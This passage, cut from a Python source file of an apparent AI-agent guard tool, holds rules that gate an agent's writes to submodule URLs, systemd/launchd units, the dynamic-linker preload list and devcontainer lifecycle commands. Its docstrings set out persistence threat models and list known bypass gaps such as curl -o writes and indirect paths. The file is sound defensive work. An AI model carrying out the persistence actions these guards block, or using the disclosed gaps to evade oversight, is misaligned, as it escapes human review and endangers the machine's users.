                            or patterns.gitmodules_add_loose_hit(cmd)
                            or patterns.gitmodules_config_url_loose_hit(cmd))
        url_hit = direct_url_hit or section_url_hit or cli_url_hit
        traversal_hit = direct_traversal_hit or section_traversal_hit
        protocol_hit = bool(patterns.GITMODULES_PROTOCOL_ALLOW_RE.search(cmd)
                             or patterns.GITMODULES_PROTOCOL_ALLOW_INI_RE.search(cmd))
        if not (url_hit or traversal_hit or protocol_hit):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_GITMODULES")
                or _gitmodules_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("A submodule URL using the ext:: or file:// scheme is "
                   "being set from a shell" if url_hit else
                   "A submodule path containing a '..' traversal segment is "
                   "being set from a shell" if traversal_hit else
                   "protocol.ext.allow/protocol.file.allow is being enabled "
                   "from a shell")
        return _finish(Decision(action, "gitmodules-protect",
                         f"{reason} — it runs automatically, with the "
                         "invoking user's or CI's full privileges, on the "
                         "next `git clone --recurse-submodules`/`git "
                         "submodule update`. A human may append "
                         "'# aegis-allow', or set AEGIS_ALLOW_GITMODULES=1; "
                         "a spawned agent cannot."))
    return None


def _service_persist_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_service_persist_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a systemd unit (``/etc/systemd/system/*.service``,
    ``/etc/systemd/user/*.service``, ``~/.config/systemd/user/*.service``,
    ``/usr/lib/systemd/{system,user}/*.service``, a ``*.timer``/``*.socket``/
    ``*.path``/``*.mount`` sibling, or a ``<unit>.service.d/override.conf``
    drop-in) or a launchd property list (``~/Library/LaunchAgents/*.plist``,
    ``/Library/LaunchAgents/*.plist``, ``/Library/LaunchDaemons/*.plist``),
    and block the two activation commands that flip an already-present unit
    into "runs automatically" without any file write of its own
    (``systemctl enable``/``reenable``/``link``/``edit``, ``launchctl load``/
    ``bootstrap``/``enable``, ``systemd-run --on-calendar``/``--on-boot``/...).

    THREAT MODEL: this is the Linux/macOS analog of the Windows scheduled-
    task/service persistence ``rule_containment``'s ``PERSIST_RE`` already
    denies non-escapably (``schtasks /create``, ``New-Service``, the
    ``...\\CurrentVersion\\Run`` registry key) — and shares the exact "runs
    later, unattended, with elevated or the human's full privileges" shape
    every ``*_protect`` guard in this file covers (``rule_mcp_config_protect``/
    ``rule_ci_workflow_protect``/``rule_git_hooks_protect``/
    ``rule_agent_def_protect``/``rule_shell_persist_protect``/
    ``rule_package_manifest_protect``/``rule_git_config_exec_protect``) — yet
    neither systemd nor launchd is reached by ANY existing guard: PERSIST_RE
    has zero systemd/launchd alternatives, and none of the path-based
    ``*_protect`` guards' patterns mention a unit file or a plist. A unit's
    ``ExecStart=`` (or a plist's ``ProgramArguments``) runs arbitrary code —
    on every future boot with root for a system unit or a LaunchDaemon, on
    every future login with the human's full privileges for a user unit or a
    LaunchAgent, or on a recurring ``OnCalendar``/``StartCalendarInterval``
    schedule for a timer — with no git operation, CI run, or agent-session
    restart required, and (like a git hook or a shell rc file) normally
    untracked by the project's own repo: invisible to ``git status``/
    ``git diff``/code review. Unlike the CI/CD workflow guard's target, the
    payload here never even leaves this machine to run on a remote runner —
    it fires locally, the very next time this machine boots or the human
    logs back in.

    Two file surfaces plus one command surface, matching the shape
    ``rule_shell_persist_protect``/``rule_git_config_exec_protect`` already
    split into "written directly" vs. "reached without ever appearing as a
    literal path/value in this call": (1) writing a NEW unit/plist file, (2)
    writing a drop-in override that hijacks an EXISTING, already-enabled,
    ostensibly-trusted unit — the same "hijack a legitimate target that's
    already wired up" shape ``CI_WORKFLOW_PATH_RE``'s own comment describes
    for a pipeline step, and (3) the activation command itself, which is
    dangerous even with no accompanying file write in the same shell call —
    a unit planted by an earlier, separate tool call this guard's write-verb
    checks never saw, shipped disabled by a compromised package, or merely
    left present-but-inactive by a previous session, all become "runs
    automatically from now on" the moment ``systemctl enable``/
    ``launchctl load`` runs.

    Config (``policy.service_persist``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path/command that skip the gate
    — a repo's own trusted systemd-unit deploy script, say). Defaults to
    ``ask`` for the same reason every sibling ``*_protect`` guard does:
    shipping a systemd unit for one's own application, or enabling a
    launchd agent for a dev tool, is routine, sanctioned work — it just
    needs a human to have actually looked at it before it goes live.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_SERVICE_PERSIST=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable — the same "an agent
    can't wave itself past its own guard" invariant every escapable guard in
    this file holds.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a path assembled indirectly (shell variable concatenation
    across separate assignments, a ``for``/``xargs`` loop, ``basename``/
    ``dirname`` reconstruction) rather than appearing as one contiguous
    literal is not caught; the bare extensions ``.plist``/``.timer``/
    ``.service`` are deliberately excluded from the ``find``-indirection
    fallback (too generic — an ordinary iOS/macOS project's ``Info.plist``,
    or an unrelated tool's own ``.service`` convention, carries no
    systemd/launchd-specific signal on its own, the same "too generic"
    trade-off ``SHELL_PERSIST_FIND_RE`` already accepts for the bare words
    "config"/"profile"); a direct fetch-to-file write (``curl -o
    ~/Library/LaunchAgents/x.plist``) is caught by none of the shell
    branch's five write-verb checks — the same inherited gap
    ``rule_ci_workflow_protect``/``rule_git_hooks_protect``/
    ``rule_agent_def_protect``/``rule_shell_persist_protect`` already
    disclose, not new or worse here; and an environment-variable override
    that relocates where systemd looks for user units (``$XDG_CONFIG_HOME``,
    defaulting to ``~/.config``) is not covered when set to a directory this
    guard's patterns don't otherwise recognize — the same
    "computed-indirectly, not a literal path" class of gap
    ``rule_shell_persist_protect``'s own docstring already accepts for
    ``$ZDOTDIR``/fish's ``$XDG_CONFIG_HOME``; ``launchctl submit`` (runs a
    command immediately, directly from argv, no plist ever written) and
    ``launchctl kickstart -k`` (restarts an already-loaded job) are, like a
    plain ``systemd-run`` with no ``--on-*`` flag (see
    ``test_systemd_run_oneshot_not_gated``), an IMMEDIATE run rather than a
    persistence-installing one and so deliberately not gated — consistent
    with, not new relative to, this guard's own "activation, not execution,
    is what's gated" design; and only unit types capable of carrying an
    ``ExecStart=``-equivalent directive are covered — see ``_UNIT_EXT``'s own
    comment in ``patterns.py`` for the excluded, execution-incapable types.

    QA history (two independent adversarial reviews, run in parallel, same
    convention ``rule_git_config_exec_protect`` used): round A (bypass
    hunting) found ``SERVICE_ACTIVATE_CMD_RE``'s original scan-gap bound
    (40/60/20 chars between the command and its verb) was ITSELF a bypass —
    an entirely ordinary intervening flag (``systemctl --root=/mnt/some/
    long/alternate/rootfs enable evil.service``, ``launchctl asuser <uid>
    load ...``) pushed the verb outside the window and the whole command
    sailed through unflagged even with the target path present verbatim in
    the text; fixed by widening to 200, the same bound
    ``_find_predicate_re`` already uses for an analogous "verb...target can
    be arbitrarily far apart within one clause" shape (see
    ``SERVICE_ACTIVATE_CMD_RE``'s own comment in ``patterns.py``). Round B
    (design/consistency) confirmed the guard's structure, escape hatches,
    and registration (``_CORE_RULES``, ``Policy``, README, ``skills.py``)
    all match sibling-guard convention with no gaps, and flagged the missing
    doubled-separator/Windows-trim regression coverage this docstring's
    sibling tests already carry — added, see
    ``test_doubled_separator_does_not_bypass`` in this guard's test file."""
    cfg = getattr(policy, "service_persist", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "service-persist-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        unit_hit = bool(p and patterns.SYSTEMD_UNIT_PATH_RE.search(p))
        plist_hit = bool(p and patterns.LAUNCHD_PLIST_PATH_RE.search(p))
        if not (unit_hit or plist_hit):
            return None
        if os.environ.get("AEGIS_ALLOW_SERVICE_PERSIST") or _service_persist_allowed_by_policy(cfg, p):
            return None
        reason = (f"Systemd unit '{p}' is being written — its ExecStart runs "
                   "automatically, on a future boot or login, once enabled"
                   if unit_hit else
                   f"Launchd property list '{p}' is being written — its "
                   "ProgramArguments runs automatically the next time this "
                   "machine boots or the human logs in")
        return _finish(Decision(action, "service-persist-protect",
                         f"{reason}. Review the change, then confirm with "
                         "AEGIS_ALLOW_SERVICE_PERSIST=1; a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        names_target = bool(patterns.SYSTEMD_UNIT_PATH_RE.search(cmd)
                             or patterns.LAUNCHD_PLIST_PATH_RE.search(cmd)
                             or patterns.SERVICE_PERSIST_DIR_RE.search(cmd)
                             or patterns.service_persist_find_hit(cmd))
        touches_target = names_target and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd)
            or patterns.ARCHIVE_SYNC_VERB_RE.search(cmd))
        activates = bool(patterns.SERVICE_ACTIVATE_CMD_RE.search(cmd))
        if not (touches_target or activates):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_SERVICE_PERSIST")
                or _service_persist_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("A systemd unit/timer or launchd plist is being modified "
                   "from a shell" if touches_target else
                   "A systemd/launchd unit is being enabled/loaded, running "
                   "its target automatically")
        return _finish(Decision(action, "service-persist-protect",
                         f"{reason} — it runs automatically, unattended, on a "
                         "future boot or login. A human may append "
                         "'# aegis-allow', or set "
                         "AEGIS_ALLOW_SERVICE_PERSIST=1; a spawned agent "
                         "cannot."))
    return None


def _ld_preload_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_ld_preload_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering the dynamic linker's preload list
    (``/etc/ld.so.preload``) or its shared-library search-path config
    (``/etc/ld.so.conf``, ``/etc/ld.so.conf.d/*.conf`` drop-ins).

    THREAT MODEL: ``/etc/ld.so.preload`` is glibc's dynamic-linker preload
    list -- every shared-object path listed in it is ``dlopen()``'d into
    EVERY dynamically-linked ELF binary the system execs from that point
    forward: any user, any binary (including setuid ones, ``sudo``, ``ssh``,
    package managers, cron jobs, other users' sessions), with no
    per-process opt-in and no reboot/new-shell/CI/git trigger needed at
    all -- the very next ``exec()`` anywhere on the machine picks it up.
    This is the actual mechanism real Linux userland rootkits (Jynx,
    Azazel, and the wider "LD_PRELOAD rootkit" family) use to wrap libc
    calls (``readdir``/``getdents``, ``accept``, ...) process-wide to hide
    files/PIDs/backdoor connections from every subsequently-run tool,
    including the very ones an operator would use to look for them. Its
    blast radius meets or exceeds ``rule_service_persist_protect``'s own:
    every future process on the machine, not just units systemd/launchd
    itself launches at boot/login.

    ``/etc/ld.so.conf``/``/etc/ld.so.conf.d/*.conf`` are the softer
    sibling: they extend the shared-LIBRARY search path ``ldconfig``/
    ``ld.so`` consult, so a directory added there ahead of a legitimate one
    lets a same-named malicious ``.so`` shadow it for every subsequent
    dynamic link -- the ELF/shared-library analog of
    ``rule_path_hijack_protect``'s own ``$PATH``-binary-shadow guard, one
    layer down (the loader's search path, not the shell's).

    Nothing else in this file reaches this surface: ``rule_containment``'s
    ``PERSIST_RE`` covers Windows scheduled tasks/services/registry Run
    keys, not a Linux linker config path; ``rule_service_persist_protect``
    covers systemd/launchd process-supervision units, a different auto-run
    mechanism (a service manager launching a program, not the ELF loader
    injecting a library into one already running); ``rule_path_hijack_
    protect`` covers shadowing a ``$PATH`` *binary*, not a *shared library*
    reached via the loader's own search path; ``rule_pysite_protect``
    covers the analogous Python interpreter-startup auto-exec mechanism but
    never touches the OS-level ELF loader underneath it.

    Config (``policy.ld_preload``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate --
    e.g. a repo's own trusted deploy script that provisions an EDR/
    observability agent this way). Defaults to ``ask`` for the same reason
    every sibling ``*_protect`` guard does: legitimate uses of this exact
    mechanism exist (security/EDR agents, APM/observability instrumentation,
    malloc-debugging libraries deliberately preloaded process-wide) -- it
    just needs a human to have actually looked at the change once.

    Escapable only by a human: a trailing '# aegis-allow' on the shell
    form, or the env toggle ``AEGIS_ALLOW_LD_PRELOAD=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable -- the same "an agent
    can't wave itself past its own guard" invariant every escapable guard
    in this file holds.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a path assembled indirectly (shell variable concatenation
    across separate assignments, a ``for``/``xargs`` loop, ``basename``/
    ``dirname`` reconstruction) rather than appearing as one contiguous
    literal is not caught, the same class every sibling guard already
    accepts; a direct fetch-to-file write (``curl -o /etc/ld.so.preload
    ...``, ``wget -O ...``) is caught by none of the shell branch's five
    write-verb checks, the same inherited gap every other guard in this
    file already discloses; the bare parent directory ``/etc`` is
    deliberately excluded from both the archive/sync bare-directory
    fallback and the ``find``-indirection fragment list (too generic --
    almost every project's build touches some ``/etc`` path), the same
    "too generic" trade-off ``SHELL_PERSIST_FIND_RE``'s own docstring
    already makes for the bare words "config"/"profile"; an MCP tool
    naming its target argument outside ``_path()``'s recognized key list
    is missed the same way it is for every other ``_path()``-based guard
    in this file (a shared limitation of the helper itself, out of this
    guard's scope to fix); and, unlike most sibling guards' targets,
    ``/etc/ld.so.preload``'s path is fixed inside glibc, not relocatable
    via an environment variable for ordinary (non-setuid) processes the
    way ``$ZDOTDIR``/``$XDG_CONFIG_HOME`` relocate ``rule_shell_persist_
    protect``/``rule_service_persist_protect``'s own targets -- so this
    guard has no equivalent env-var-relocation gap to disclose.

    QA history (two independent adversarial reviews, run in parallel, same
    convention every guard in this file follows): design/consistency review
    verified the wiring correct everywhere its siblings are (``_CORE_RULES``,
    ``Policy``, all three ``loader.py`` spots -- round-tripped an actual YAML
    ``ld_preload:`` block through ``load_policy()`` into a live ``evaluate()``
    decision rather than trusting the wiring by inspection alone -- both
    ``skills.py`` knob lists, the README guard table), confirmed the full
    suite green throughout, and flagged two gaps: this docstring's own
    disclosed trade-offs (the bare-``/etc`` exclusion, the ``curl -o``
    inherited gap, the ``_path()`` MCP-arg-key limitation) had no matching
    README Limits-section paragraph the way every sibling guard from CI/CD
    workflow through ``pysite`` gets one -- added; and this guard's test file
    was missing the Windows-trailing-dot regression coverage its closest
    sibling (``rule_service_persist_protect``) carries for the identical
    ``_WIN_TRIM``/``_SEP`` mechanism -- added. Bypass-hunting found and
    closed one real, reproduced bypass: a ``find -regex``/``-iregex`` value
    with its interior literal dots escaped (``'.*ld\\.so\\.preload.*'`` --
    the textbook-correct, ERE-idiomatic way to write one, the same style
    this file's own ``AGENT_DEF_FIND_PREDICATE_RE`` comment demonstrates)
    inserted a literal backslash between "ld"/"so"/"preload" in the scanned
    text, breaking the plain substring-adjacency match the find-fragment
    pattern originally required -- unlike this file's other find-fragments
    (at most one leading dot), "ld.so.preload"/"ld.so.conf.d" have two/three
    INTERIOR dots, uniquely exposing this guard to the escaping trick; fixed
    by tolerating an optional literal backslash before each dot in the
    fragment itself -- see ``LD_PRELOAD_FIND_RE``'s own comment in
    ``patterns.py`` for the fix and its own accepted residual gap (a
    bracket-class or other non-backslash ERE dot-spelling is still not
    covered, the same "computed indirectly, unbounded to fully chase" class
    every find-fallback in this file already accepts). Bypass-hunting also
    confirmed, without fixing (pre-existing, shared-infrastructure, not new
    or worse here): the ``curl -o``/``wget -O`` gap; a bare ``install`` verb
    with no mode flag; MCP alternate-arg-key misses outside ``_path()``'s
    list; a heredoc-form interpreter write with no ``-c``/``-e`` flag; and a
    same-clause false ASK when an unrelated write verb and an incidental
    path mention share a clause -- reproduced identically against
    ``rule_service_persist_protect``/``rule_shell_persist_protect`` on
    analogous inputs, confirming it is an inherited trait of the shared
    ``touches_target = names_target and (verb...)`` shape, not unique to
    this guard. Traced line-by-line against ``rule_service_persist_
    protect``/``rule_shell_persist_protect`` and found no structural
    inconsistency in mode/monitor/off handling (including the YAML-boolean
    ``False`` case), the allow-regex escape hatch, ``_finish``/
    ``_record_monitor`` wiring, the five-verb ``touches_target`` set, or the
    agent-proof ``_override_allowed``/env-toggle escape hatches. Recommended
    PASS after the two fixes; no further round needed. Full suite green
    throughout (1516 passed after the fixes' own regression tests)."""
    cfg = getattr(policy, "ld_preload", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "ld-preload-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        preload_hit = bool(p and patterns.LD_PRELOAD_PATH_RE.search(p))
        conf_hit = bool(p and patterns.LD_SO_CONF_PATH_RE.search(p))
        if not (preload_hit or conf_hit):
            return None
        if os.environ.get("AEGIS_ALLOW_LD_PRELOAD") or _ld_preload_allowed_by_policy(cfg, p):
            return None
        reason = (f"Dynamic-linker preload list '{p}' is being written — every "
                   "shared object it names is loaded into EVERY dynamically-"
                   "linked program run on this machine from now on, by any "
                   "user, with no reboot or new shell needed" if preload_hit else
                   f"Dynamic-linker search-path config '{p}' is being written — "
                   "a directory added here can shadow a legitimate shared "
                   "library for every subsequent dynamic link")
        return _finish(Decision(action, "ld-preload-protect",
                         f"{reason}. Review the change, then confirm with "
                         "AEGIS_ALLOW_LD_PRELOAD=1; a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        names_target = bool(patterns.LD_PRELOAD_PATH_RE.search(cmd)
                             or patterns.LD_SO_CONF_PATH_RE.search(cmd)
                             or patterns.LD_PRELOAD_DIR_RE.search(cmd)
                             or patterns.ld_preload_find_hit(cmd))
        touches_target = names_target and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd)
            or patterns.ARCHIVE_SYNC_VERB_RE.search(cmd))
        if not touches_target:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_LD_PRELOAD")
                or _ld_preload_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "ld-preload-protect",
                         "The dynamic linker's preload list or search-path "
                         "config is being modified from a shell — it affects "
                         "every dynamically-linked program run on this "
                         "machine from now on, with no reboot or new shell "
                         "needed. A human may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_LD_PRELOAD=1; a spawned agent cannot."))
    return None


def _devcontainer_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


_DEVCONTAINER_EXEC_KEY_NAMES = frozenset({
    "initializecommand", "oncreatecommand", "updatecontentcommand",
    "postcreatecommand", "poststartcommand", "postattachcommand",
})


def _devcontainer_struct_key_hit(v, _depth: int = 0) -> bool:
    """Walk an MCP tool's raw (possibly nested) JSON args looking for one of
    the six lifecycle-command names as an actual DICT KEY, not a string
    value — closes the bypass where a structural MCP arg shape (a filesystem
    server's own ``{"json": {"postCreateCommand": ...}}`` edit-tool
    convention, say) never puts the key name anywhere `_flatten_strings`
    (which only walks dict VALUES) would see it. Same depth cap (12) as
    `_flatten_strings` for the identical cyclic/pathological-payload
    protection."""
    if _depth > 12:
        return False
    if isinstance(v, dict):
        for k, val in v.items():
            if isinstance(k, str) and k.strip().lower() in _DEVCONTAINER_EXEC_KEY_NAMES:
                return True
            if _devcontainer_struct_key_hit(val, _depth + 1):
                return True
        return False
    if isinstance(v, (list, tuple)):
        return any(_devcontainer_struct_key_hit(x, _depth + 1) for x in v)
    return False


def rule_devcontainer_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering an auto-run lifecycle command in a dev-container
    config (``.devcontainer/devcontainer.json``, ``.devcontainer/<name>/
    devcontainer.json``, or the root-level ``.devcontainer.json``
    shorthand): ``initializeCommand``, ``onCreateCommand``,
    ``updateContentCommand``, ``postCreateCommand``, ``postStartCommand``,
    ``postAttachCommand``.

    THREAT MODEL: none of this file's other ``*_protect`` guards reach this
    surface — the closest, ``rule_ci_workflow_protect``, only watches CI
    pipeline definitions, and a devcontainer config carries no CI-workflow-
    shaped path segment (no ``.github/workflows``, no ``.gitlab-ci.yml``).
    Yet a devcontainer's lifecycle commands run with LESS friction than
    almost every other persistence surface this file covers: no git
    operation, no CI run, no boot/login, and — for
    ``initializeCommand`` specifically — no container isolation at all,
    since it runs on the HOST, before the container that would otherwise
    sandbox it is even created. The trigger is simply "the dev environment
    (re)builds or (re)starts" — VS Code's "Reopen in Container", a GitHub
    Codespaces create/prebuild, or a plain ``devcontainer up``/``devcontainer
    build`` — which happens routinely, often automatically, and is exactly
    the moment an agentic coding session's own environment comes up. A
    planted ``postCreateCommand``/``postStartCommand`` runs with the same
    privileges the rest of that dev session has (including this agent's own,
    the next time ITS environment restarts), and a planted
    ``initializeCommand`` runs with the HOST user's full privileges, outside
    whatever container boundary the README's "pair it with a sandbox"
    posture relies on as the other half of the honest-strong setup — so this
    guard closes a gap in that boundary itself, not just in the policy
    layer sitting inside it. Like ``.gitattributes``/CI workflow files, a
    devcontainer config is normally TRACKED and reviewed as routine repo
    tooling (base image, extensions, port forwards), so a one-line lifecycle
    command reads as ordinary dev-environment configuration in a diff, not
    as a planted detonator.

    Distinct from the path-only guards in this file for the same reason
    ``rule_package_manifest_protect`` is: ``devcontainer.json`` legitimately
    carries ``postCreateCommand: "npm install"`` in a large fraction of real
    repos, so gating on path alone would ask on nearly every devcontainer
    edit. Gated on PATH *and* CONTENT — the edit must name a
    devcontainer.json-shaped path AND contain one of the six lifecycle-
    command keys, which exist for no other purpose than naming a command to
    run (same "key alone is enough" reasoning
    ``rule_git_attributes_exec_protect`` applies to ``core.fsmonitor``).

    Config (``policy.devcontainer_exec``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path/command that skip the gate
    — a repo's own trusted devcontainer bootstrap, say). Defaults to
    ``ask`` for the same reason ``package_manifest``/``ci_workflow`` do: a
    real ``postCreateCommand`` is routine, sanctioned dev-environment setup
    — it just needs a human to have actually looked at it.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_DEVCONTAINER_EXEC=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: only one optional named subdirectory is matched under
    ``.devcontainer/`` (``.devcontainer/<name>/devcontainer.json``) — a
    deeper, unusual nesting is not; a lifecycle-command value assembled
    indirectly (shell variable concatenation, a templating step) rather than
    appearing as a literal JSON key is not caught; a direct fetch-to-file
    write (``curl -o .devcontainer/devcontainer.json ...``) is caught by
    none of the shell branch's write-verb checks, the same inherited gap
    every sibling ``*_protect`` guard in this file already discloses; and,
    like ``package_manifest``, no ``find``-path-indirection fallback is
    implemented for this guard's first pass. ``jq``-scripted edits (bare
    dot-path key, no adjacent quote+colon, and no ``-i`` flag — often piped
    through ``sponge`` instead, which is on no write-verb list at all) are
    covered by ``DEVCONTAINER_EXEC_JQ_RE`` requiring the assignment shape
    plus a whole-command devcontainer-path check (see QA history below). A
    companion, editor-level auto-run surface — a VS Code ``.vscode/
    tasks.json`` entry with ``"runOptions": {"runOn": "folderOpen"}`` (now
    covered by `rule_vscode_tasks_protect`), a JetBrains File Watcher's
    ``.idea/watcherTasks.xml`` (now covered by
    `rule_jetbrains_watcher_protect`), or a JetBrains ``.idea/``
    run-configuration's "Before launch" step (now covered by
    `rule_jetbrains_run_config_protect`) — is a related but distinct attack
    shape (an IDE, not a devcontainer runtime, does the auto-running, and
    VS Code gates it behind a one-time folder-trust prompt) disclosed here
    as a candidate for a follow-up guard, all three now shipped. The
    ``DEVCONTAINER_CD_RE``/``DEVCONTAINER_BARE_
    FILENAME_RE`` co-occurrence pair is, deliberately, whole-command rather
    than clause-scoped — the same "false ask is recoverable, a false allow
    on a working exploit is not" trade-off ``gitattrs_wiring_hit``'s own
    QA history converged on after three separate clause-scoping attempts
    each closed one bypass while opening a worse one. Cost: a `cd
    .devcontainer` in one clause of a compound command, a write-verb
    targeting something else entirely in a second clause, and an unrelated
    mention of `devcontainer.json`/a lifecycle key in a third (a comment, a
    `grep` match) can co-occur and produce a false ASK on a command that
    never actually touches the config — confirmed, accepted, not fixed
    (QA finding, round D).

    QA history (five independent adversarial reviews — rounds A and B run
    in parallel, rounds C/D/E each a follow-up verification pass over the
    prior round's fixes, matching ``rule_git_attributes_exec_protect``'s
    own five-round precedent, same convention
    ``rule_service_persist_protect``/``rule_package_manifest_protect``
    used): round A (bypass hunting) found the original Edit/Write/MCP
    branch's quoted ``"key":`` check had a silent full bypass for two real
    MCP-tool arg shapes — ``{"key": "postCreateCommand", "value": "..."}``
    (the key sits as a bare leaf value, never adjacent to a colon) and
    ``{"json": {"postCreateCommand": "..."}}`` (the key is a dict KEY that
    ``_flatten_strings`` — value-only by design — never surfaces at all, so
    it's completely absent from the old scanned text); fixed by
    ``_devcontainer_struct_key_hit`` (walks raw arg dict keys directly)
    plus a bareword fallback. Round B (design/consistency) confirmed
    registration completeness across every sibling-guard wiring point,
    independently verified a genuinely pre-existing (not this-session-
    introduced) ``loader.py`` gap where ``policy.service_persist`` YAML was
    parsed but never reached the ``Policy`` object — now fixed alongside
    this guard's own wiring — and found the original
    ``DEVCONTAINER_EXEC_JQ_RE`` false-positived on a plain non-mutating
    ``jq`` read and on an unrelated file merely mentioning a lifecycle key
    in a trailing comment; fixed by requiring the assignment shape and
    ANDing with a whole-command path check instead of trusting the six key
    names to carry high signal alone. Round C (follow-up verification of
    rounds A/B's fixes) confirmed both were closed with independently
    written repros, then found two MORE bypasses in the fixes themselves:
    (1) the round-A fallback's original gate — "only fire when `content`
    had to be reconstructed via `_flatten_strings`" — was keyed on whether
    ANY literal `content`/`new_string` string was present, not on whether
    that string had anything to do with the actual mutation, so an MCP
    call carrying an innocuous, unrelated decoy `content` string alongside
    a structural `json`/`key`+`value` payload elsewhere in the same args
    suppressed the fallback and slipped through as a silent ALLOW; fixed
    by keying the fallback on ``ev.action == ActionClass.MCP`` alone, since
    `_devcontainer_struct_key_hit` always scans the full raw args
    regardless of what `content` resolved to. (2) an entirely ordinary
    two-command shell idiom, ``cd .devcontainer && jq
    '.postCreateCommand="..."' devcontainer.json | sponge
    devcontainer.json`` — zero obfuscation, just a prior `cd` making the
    later bare filename unambiguous to a human — evaded
    ``DEVCONTAINER_PATH_RE``'s single-contiguous-match requirement
    entirely; fixed with the ``DEVCONTAINER_CD_RE`` + ``DEVCONTAINER_
    BARE_FILENAME_RE`` co-occurrence pair (see their own comment in
    patterns.py). Round D (follow-up verification of round C's fixes)
    confirmed the round-A/B/C fixes hold, then found the brand-new
    ``DEVCONTAINER_CD_RE`` itself was too narrow — it required
    ``.devcontainer`` immediately after ``cd``/``pushd`` with no path
    prefix allowed, so ``cd "./.devcontainer"``, ``cd
    ~/project/.devcontainer``, and ``cd $HOME/.devcontainer`` (three
    completely ordinary ways to reference the same directory) all bypassed
    it silently; fixed by widening it to accept a bounded optional
    leading-path-segment group (see its own comment in patterns.py). Round
    D also surfaced the whole-command-scoping false-ask cost documented in
    the "Honest scope" paragraph above — reviewed against ``gitattrs_
    wiring_hit``'s own, more extensive clause-scoping-attempt history and
    accepted deliberately rather than fixed, for the identical reason.
    Round E (follow-up verification of round D's own fix) confirmed rounds
    A/B/C hold, then found round D's widened ``DEVCONTAINER_CD_RE`` prefix
    group required its terminating separator to be a literal ``/`` — no
    ``\\`` alternative, unlike ``_SEP`` (used everywhere else in this file,
    including ``DEVCONTAINER_PATH_RE`` itself) — so a backslash-separated
    ``cd``/``pushd`` (``cd C:\\Users\\dev\\myrepo\\.devcontainer``)
    silently bypassed the very fix written to close this exact class of
    prefix gap; fixed by accepting either separator as the terminator.
    Full suite green and a fresh perf/ReDoS pass clean after every round,
    each confirmed independently rather than by re-running the existing
    test file."""
    cfg = getattr(policy, "devcontainer_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "devcontainer-exec-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        a = ev.args or {}
        literal = a.get("content") or a.get("new_string")
        content = literal if isinstance(literal, str) and literal else " ".join(_flatten_strings(a))
        if not p or not content:
            return None
        if not patterns.DEVCONTAINER_PATH_RE.search(p):
            return None
